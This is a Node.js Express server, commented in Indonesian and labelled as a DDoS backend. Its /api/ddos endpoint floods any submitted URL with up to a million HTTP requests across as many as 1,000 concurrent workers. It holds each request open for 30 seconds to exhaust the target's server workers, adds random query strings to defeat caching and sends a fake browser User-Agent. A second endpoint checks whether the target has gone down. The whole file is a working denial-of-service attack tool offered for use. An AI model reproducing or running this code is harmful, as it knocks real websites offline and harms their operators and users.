/* ============================================================
   💀 DDOS BACKEND — Node.js Engine
   ============================================================ */
const express = require('express');
const axios   = require('axios');
const cors    = require('cors');
const path    = require('path');
const http    = require('http');
const https   = require('https');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

/* ============================================================
   ⚙️ KONFIGURASI
   ============================================================ */
const MAX_CONCURRENCY = 1000;      // max worker paralel
const REQUEST_TIMEOUT = 30000;     // 30 detik hold request (biar worker server target penuh)

// Keep-alive agent → koneksi persisten (lebih efisien dari buka-tutup)
const httpAgent  = new http.Agent({ keepAlive: true, maxSockets: MAX_CONCURRENCY });
const httpsAgent = new https.Agent({ keepAlive: true, maxSockets: MAX_CONCURRENCY });

/* ============================================================
   🚀 ENDPOINT: /api/ddos — mulai serangan
   ============================================================ */
app.post('/api/ddos', async (req, res) => {
  const { url, total, concurrency, method } = req.body;

  if (!url) return res.status(400).json({ error: 'URL wajib diisi' });

  const TOTAL  = Math.min(parseInt(total) || 5000, 1000000);
  const CONC   = Math.min(parseInt(concurrency) || 200, MAX_CONCURRENCY);
  const METHOD = (method || 'GET').toUpperCase();

  let ok = 0, fail = 0, sent = 0;
  const start = Date.now();

  // Worker pool
  async function worker() {
    while (sent < TOTAL) {
      sent++;
      try {
        await axios({
          url: `${url}${url.includes('?') ? '&' : '?'}_b=${sent}_${Math.random()}`,
          method: METHOD,
          timeout: REQUEST_TIMEOUT,
          httpAgent, httpsAgent,
          validateStatus: () => true,   // semua status dianggap OK (2xx, 3xx, 4xx, 5xx)
          headers: {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': '*/*',
            'Cache-Control': 'no-cache'
          }
        });
        ok++;
      } catch (e) {
        fail++;
      }
    }
  }

  // Spawn workers
  const workers = [];
  for (let i = 0; i < CONC; i++) workers.push(worker());

  try {
    await Promise.all(workers);
  } catch (e) {}

  const elapsed = ((Date.now() - start) / 1000).toFixed(2);
  const rps = (sent / elapsed).toFixed(1);

  console.log(`💀 Selesai: ${sent} request | OK ${ok} | FAIL ${fail} | ${rps} RPS | ${elapsed}s`);

  res.json({
    success: true,
    url,
    total: sent,
    ok,
    fail,
    rps: parseFloat(rps),
    elapsed: parseFloat(elapsed)
  });
});

/* ============================================================
   🩺 ENDPOINT: /api/health — cek target up/down dari server
   ============================================================ */
app.post('/api/health', async (req, res) => {
  const { url } = req.body;
  if (!url) return res.status(400).json({ error: 'URL wajib' });

  const start = Date.now();
  try {
    const r = await axios.get(url, {
      timeout: 5000,
      httpAgent, httpsAgent,
      validateStatus: () => true
    });
    res.json({
      up: true,
      status: r.status,
      ms: Date.now() - start
    });
  } catch (e) {
    res.json({
      up: false,
      error: e.code || e.message,
      ms: Date.now() - start
    });
  }
});

/* ============================================================
   🚀 START SERVER
   ============================================================ */
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log('═══════════════════════════════════════════');
  console.log('💀  DDOS BRUTAL BACKEND RUNNING');
  console.log('═══════════════════════════════════════════');
  console.log(`🌐 Buka: http://localhost:${PORT}`);
  console.log(`⚡ Max Concurrency: ${MAX_CONCURRENCY}`);
  console.log(`⏱️  Request Timeout: ${REQUEST_TIMEOUT}ms`);
  console.log('═══════════════════════════════════════════');
});